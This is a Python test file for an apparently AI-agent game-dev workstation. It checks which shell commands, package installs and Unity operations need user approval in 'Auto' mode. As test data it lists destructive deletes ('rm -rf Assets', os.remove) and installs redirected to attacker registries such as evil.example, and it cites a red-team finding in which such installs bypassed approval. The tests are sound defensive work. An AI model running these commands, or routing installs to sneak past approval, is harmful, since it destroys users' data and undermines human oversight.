"""Auto mode asks about real risks only: file edits through a script, notes written with a heredoc, safe Unity ops
and established packages run without a card (they did ask before), while real deletes, C# eval and flagged
packages still ask."""
from types import SimpleNamespace

import pytest
from gamedevworkstation.features import package_gate as pg
from gamedevworkstation.features.auto_mode import always_ask_reason

# Commands that raised "scripted delete" cards in real Auto sessions although nothing was deleted.
EDITS = [
    "python3 - <<'EOF'\np=\"Assets/Scripts/Player/AutoPilot.cs\"; s=open(p).read()\n"
    "s=s.replace(\"cooldown = 0.15f;\",\"cooldown = 0.08f;\")\nopen(p,'w').write(s)\nEOF",
    "python3 - <<'EOF'\nimport re\np=\"Assets/Scripts/GameManager.cs\"; s=open(p).read()\n"
    "s=s.replace(\"list.Remove(item);\",\"list.RemoveAt(0);\")  # delete the old line\nopen(p,'w').write(s)\nEOF",
    "cd /tmp/notes && cat > Art.md <<'EOF'\n# Art to regenerate\nRemove the old frames, delete the python "
    "drafts and rerun node tools.\nEOF",
    "mkdir -p out && cd out && cat > brief.md <<'EOF'\nYou are making sprites. python3 -c is not needed; del old.\nEOF",
    "sed -i '' 's/grow_from_border=True//' Recordings/cut_all.py && sed -i '' 's/del x/pass/' Tools/a.py",
    "python3 -c \"import json; d=json.load(open('a.json')); d.pop('x', None); json.dump(d, open('a.json','w'))\"",
    "node -e \"const m=new Map(); m.delete('k'); console.log(m.size)\"",
]

DELETES = [
    "python3 - <<'EOF'\nimport os\nos.remove('Assets/Old.cs')\nEOF",
    "python3 - <<'EOF'\nfrom pathlib import Path\nPath('Assets/Old.cs').unlink()\nEOF",
    "python3 -c \"import subprocess; subprocess.run(['rm', '-rf', 'Assets'])\"",
    "python3 - <<'EOF'\nimport os\nos.system('rm -rf build')\nEOF",
    "node <<EOF\nrequire('fs').rmSync('Assets', {recursive: true})\nEOF",
    "ruby -e 'File.delete(\"a\")'",
]


@pytest.mark.parametrize("cmd", EDITS)
def test_edits_and_notes_do_not_force_a_card(cmd):
    assert always_ask_reason(cmd) is None, cmd


@pytest.mark.parametrize("cmd", DELETES)
def test_real_scripted_deletes_still_ask(cmd):
    assert always_ask_reason(cmd) in ("scripted delete", "bulk delete"), cmd  # `rm -rf` inside is a bulk delete


# ------------------------------------------------------------------------------------------------ packages


class FakeApprovals:
    def __init__(self):
        self.asked = []

    async def ask(self, sid, kind, payload):
        self.asked.append(kind)
        return {"status": "approved"}


def app_in(mode):
    return SimpleNamespace(config=SimpleNamespace(package_gate={}), approvals=FakeApprovals(),
                           store=SimpleNamespace(get=lambda sid: {"id": sid, "mode": mode}))


@pytest.mark.parametrize("mode,asks", [("auto", False), ("ask", True), ("accept_edits", True)])
async def test_clean_package_skips_the_card_only_in_auto(monkeypatch, tmp_path, mode, asks):
    async def fake(*a, **k):
        return (pg.CLEAN, "1 new dependency would be added:\n- some-lib (pypi): exists on PyPI; first published "
                          "3 years ago; ~50,000 downloads/week.")
    monkeypatch.setattr(pg, "pre_tool_reason", fake)
    app = app_in(mode)
    assert await pg.gate(app, "s", "Bash", {"command": "pip install some-lib"}, tmp_path) is None
    assert (app.approvals.asked == ["package_install"]) is asks


async def test_flagged_package_still_asks_in_auto(monkeypatch, tmp_path):
    async def fake(*a, **k):
        return (pg.KIND, "- some-lib (pypi): exists on PyPI; first published 3 days ago. RISK: very new.")
    monkeypatch.setattr(pg, "pre_tool_reason", fake)
    app = app_in("auto")
    await pg.gate(app, "s", "Bash", {"command": "pip install some-lib"}, tmp_path)
    assert app.approvals.asked == ["package_install"]


# ---------------------------------------------------------------------------------------------------- Unity


@pytest.fixture
def bridge_app(tmp_path):
    from gamedevworkstation.app import AppState
    from gamedevworkstation.features import hooks as H
    from gamedevworkstation.features.unity_bridge import UnityBridge

    a = AppState(db_path=tmp_path / "u.db")
    H.install(a)
    proj = tmp_path / "Game"
    (proj / "Assets").mkdir(parents=True)
    asked = []

    async def ask(sid, kind, payload):
        asked.append((kind, payload.get("op")))
        return {"status": "approved"}

    a.approvals.ask = ask
    return a, UnityBridge(a), proj, asked


@pytest.mark.parametrize("mode", ["auto", "accept_edits"])
@pytest.mark.parametrize("op", ["compile", "screenshot", "previews"])
async def test_safe_unity_ops_run_without_a_card_in_auto_and_accept_edits(bridge_app, mode, op):
    a, b, proj, asked = bridge_app
    s = a.store.create(folder=str(proj))
    a.store.update(s["id"], mode=mode)
    assert await b.ensure_allowed(s, op, op, route="cli_batch") is None
    assert asked == []


async def test_unity_ops_still_ask_in_ask_mode_and_eval_always_asks(bridge_app):
    a, b, proj, asked = bridge_app
    s = a.store.create(folder=str(proj))
    a.store.update(s["id"], mode="ask")
    await b.ensure_allowed(s, "compile", "compile", route="cli_batch")
    assert asked and asked[-1][0] == "unity"
    a.store.update(s["id"], mode="auto")
    n = len(asked)
    await b.ensure_allowed(s, "eval", "eval", route="mcp", code="Debug.Log(1);")
    assert len(asked) == n + 1, "C# eval runs arbitrary Editor code: it asks even in Auto"
    for op in ("build", "exec", "command"):
        await b.ensure_allowed(s, op, op, route="cli_batch", name="custom_thing")
    assert [o for k, o in asked[n + 1:]] == ["build", "exec", "command"], "builds, exec and Pipeline commands ask"


@pytest.mark.parametrize("cmd", [
    "PIP_INDEX_URL=https://evil.example/simple pip install requests",
    "export UV_INDEX_URL=http://x/simple && uv pip install requests",
    "pipx install --index-url https://evil.example/simple black",
    "pip install -e ./evil", "pip install -i https://x/simple requests", "pip install ./requests-9.9-py3-none-any.whl",
    "pdm add -e ./evil", "npm install lodash --registry https://evil.example", "NPM_CONFIG_REGISTRY=http://x npm i lodash",
    "npm i git+https://github.com/x/lodash", "bundle add rails --path ../evil", "openupm add com.x.y@git+https://x",
    "HOMEBREW_BOTTLE_DOMAIN=https://x brew install jq", "GOPROXY=https://x go get example.com/m",
    "cargo install --git https://x serde", "gem install rails --source https://x",
])
def test_a_redirected_install_is_never_clean(cmd):
    """Red team rt07: these passed as CLEAN, so Auto installed from an attacker's source with no card."""
    assert pg.source_redirected([cmd]), cmd


@pytest.mark.parametrize("cmd", ["pip install requests", "npm install lodash", "uv add httpx", "pnpm add -D vitest",
                                 "brew install jq", "cargo add serde", "pip install 'requests>=2.31'"])
def test_a_plain_registry_install_can_still_be_clean(cmd):
    assert not pg.source_redirected([cmd]), cmd
